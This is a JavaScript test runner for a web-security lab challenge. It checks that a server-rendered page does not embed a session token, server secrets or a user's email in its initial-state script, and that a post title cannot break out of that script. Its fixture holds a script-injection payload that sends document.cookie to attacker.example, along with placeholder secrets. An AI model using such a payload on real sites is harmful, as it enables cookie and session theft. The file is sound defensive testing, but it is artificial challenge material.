const path = require("node:path");
const vm = require("node:vm");

exports.runLabTests = function runLabTests({ workspacePath, manifest }) {
  const { renderPage } = require(path.join(workspacePath, "ssr.cjs"));
  const state = () => ({
    user: { id: "u-2", displayName: "Ana", avatarUrl: "/a/u-2.png", email: "ana@lab.test", sessionToken: "lab-session-ab12cd34", role: "user" },
    feed: [{ id: "p-1", title: "</script><script>fetch('https://attacker.example/?c='+document.cookie)</script>", author: "mallory", internalScore: 0.93 }],
    config: { stripeSecretKey: "sk_lab_not_real_0000", databaseUrl: "postgres://lab:lab@db.internal/lab" },
  });
  let page = null;
  try { page = String(renderPage(state())); } catch { page = null; }
  const scripts = page === null ? [] : [...page.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)];
  const inline = scripts.find(m => /__INITIAL_STATE__/.test(m[1]))?.[1] ?? "";
  let embedded = null;
  try { const sandbox = { window: {} }; vm.runInNewContext(inline, sandbox, { timeout: 200 }); embedded = sandbox.window.__INITIAL_STATE__; } catch { embedded = null; }
  const cases = [
    { id: "session-token", title: "The session token is not embedded in the page", kind: "malicious", ok: page !== null && !page.includes("lab-session-ab12cd34") },
    { id: "server-config", title: "Server secrets and connection strings are not embedded", kind: "malicious",
      ok: page !== null && !page.includes("sk_lab_not_real_0000") && !page.includes("postgres://") },
    { id: "pii", title: "The email is not embedded for every visitor to read", kind: "malicious", ok: page !== null && !page.includes("ana@lab.test") },
    { id: "script-breakout", title: "A post title containing </script> cannot close the state script", kind: "malicious",
      ok: page !== null && scripts.length === 2 && !page.includes("</script><script>") && (page.match(/<\/script>/gi) ?? []).length === 2 },
    { id: "state-works", title: "The page still gets the user's name and the feed titles", kind: "legitimate",
      ok: embedded?.user?.displayName === "Ana" && embedded?.feed?.[0]?.title?.startsWith("</script>") && embedded.feed[0].author === "mallory" },
  ].map(entry => ({ ...entry, severity: "high" }));
  const failed = cases.filter(entry => !entry.ok).length;
  return {
    contractVersion: 1,
    executedAt: new Date().toISOString(),
    challengeId: manifest.id,
    runnerId: "web-monolith-11:v1",
    ok: failed === 0,
    cases,
    summary: { total: cases.length, failed },
  };
};

if (require.main === module) {
  Promise.resolve(exports.runLabTests({ workspacePath: process.argv[2], manifest: { id: "web-monolith-11" } }))
    .then(result => process.stdout.write(result.ok ? "pass" : "fail"));
}
